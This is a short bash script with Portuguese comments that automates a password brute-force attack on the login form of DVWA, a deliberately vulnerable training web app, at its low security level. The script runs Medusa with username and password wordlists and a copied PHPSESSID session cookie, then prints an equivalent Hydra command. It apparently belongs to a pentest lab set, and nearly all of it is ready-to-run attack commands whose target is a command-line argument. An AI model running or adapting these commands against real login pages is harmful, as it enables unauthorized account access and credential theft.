#!/bin/bash
# =============================================================
# 03_dvwa_bruteforce.sh
# Automação de tentativas de login no módulo "Brute Force" do
# DVWA (Damn Vulnerable Web Application), nível de segurança LOW.
#
# IMPORTANTE: a página de "Brute Force" do DVWA não usa token CSRF
# em nível LOW, mas exige uma sessão autenticada (cookie PHPSESSID)
# e o nível de segurança configurado como "low" no painel do DVWA.
#
# Passo manual antes de rodar este script:
#   1. Faça login no DVWA pelo navegador (usuário padrão: admin / password).
#   2. Em "DVWA Security", selecione o nível "Low" e salve.
#   3. Abra as ferramentas do navegador (F12) -> Application/Storage ->
#      Cookies -> copie o valor de PHPSESSID.
# =============================================================

TARGET="${1:-192.168.56.101}"
PHPSESSID="${2:?Uso: $0 <IP_DVWA> <PHPSESSID>}"
USERS="../wordlists/usuarios.txt"
PASSWORDS="../wordlists/senhas.txt"

echo "[*] Alvo: $TARGET"
echo "[*] Sessão: PHPSESSID=$PHPSESSID"
echo "[*] Iniciando força bruta no formulário DVWA/Brute Force com Medusa..."

medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect" \
       -m FORM-METHOD:GET \
       -m COOKIE:"PHPSESSID=${PHPSESSID}; security=low" \
       -t 4 \
       -O "resultado_dvwa_${TARGET}.txt"

echo "[+] Resultado salvo em resultado_dvwa_${TARGET}.txt"
echo
echo "Alternativa equivalente com Hydra (caso o módulo web-form do Medusa"
echo "não esteja disponível na sua instalação do Kali):"
echo
echo "hydra -L ../wordlists/usuarios.txt -P ../wordlists/senhas.txt \\"
echo "  $TARGET http-get-form \\"
echo "  \"/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:F=incorrect:H=Cookie: PHPSESSID=${PHPSESSID}; security=low\""
